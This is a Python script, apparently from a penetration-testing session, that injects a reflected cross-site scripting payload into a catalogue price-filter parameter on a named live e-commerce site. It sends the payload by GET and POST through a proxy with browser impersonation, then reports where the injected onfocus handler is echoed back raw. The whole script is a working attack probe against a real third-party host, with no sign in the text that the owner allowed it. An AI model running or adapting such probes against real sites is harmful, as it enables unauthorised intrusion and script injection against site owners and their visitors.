#!/usr/bin/env python3
"""Enumerate EVERY place the price filter echoes back, and flag escaped vs raw.

The first GET occurrence was a <link href> with &quot; (escaped). The POST render
produced a visible text input with a raw quote (not escaped). This walks all
occurrences for both methods so the difference is evidence, not a guess.
"""
import re
import sys
import time

from curl_cffi import requests as cr

PROXY = "http://127.0.0.1:9059"
PARAM = "extra_fields_sl[export_84][max]"
BASE = "https://wondertech.ua/katalog/manufacturers/cooyee"
PAYLOAD = '11/2011"autofocus onfocus=document.body.dataset.pwned=1 x="'
TOKEN = "onfocus"


def send(method, url, data=None, tries=4):
    last = ""
    for attempt in range(tries):
        try:
            if method == "GET":
                r = cr.get(url, impersonate="chrome124",
                           proxies={"http": PROXY, "https": PROXY},
                           timeout=45, allow_redirects=False)
            else:
                r = cr.post(url, data=data, impersonate="chrome124",
                            proxies={"http": PROXY, "https": PROXY},
                            timeout=45, allow_redirects=False,
                            headers={"Content-Type": "application/x-www-form-urlencoded"})
            return r.status_code, r.content or b"", ""
        except Exception as exc:
            last = "%s: %s" % (type(exc).__name__, str(exc)[:110])
            time.sleep(2 + 2 * attempt)
    return 0, b"", last


def occurrences(html, needle):
    out = []
    pos = 0
    while True:
        idx = html.find(needle, pos)
        if idx < 0:
            break
        start = html.rfind("<", 0, idx)
        end = html.find(">", idx)
        tag = re.sub(r"\s+", " ", html[start:end + 1]) if start >= 0 and end >= 0 else ""
        # does the payload survive intact or did the app encode its quote?
        escaped = "&quot;autofocus" in tag or "%22autofocus" in tag
        out.append((escaped, tag))
        pos = idx + len(needle)
        if len(out) >= 20:
            break
    return out


def report(label, status, body, err):
    html = body.decode("utf-8", "replace")
    print("\n" + "=" * 72)
    print("### %s" % label)
    print("  status=%s size=%d%s" % (status, len(body), ("  ERR=" + err) if err else ""))
    occ = occurrences(html, TOKEN)
    print("  occurrences of the handler: %d" % len(occ))
    raw_n = sum(1 for esc, _ in occ if not esc)
    print("  RAW (would execute): %d   escaped: %d" % (raw_n, len(occ) - raw_n))
    for esc, tag in occ[:6]:
        print("  [%s] %s" % ("ESCAPED" if esc else "RAW", tag[:330]))


url_get = "%s?%s=%s" % (BASE, PARAM, PAYLOAD)
s, b, e = send("GET", url_get)
report("GET %s" % url_get[:150], s, b, e)

s2, b2, e2 = send("POST", BASE, data={PARAM: PAYLOAD})
report("POST %s  body %s=%s" % (BASE, PARAM, PAYLOAD[:60]), s2, b2, e2)
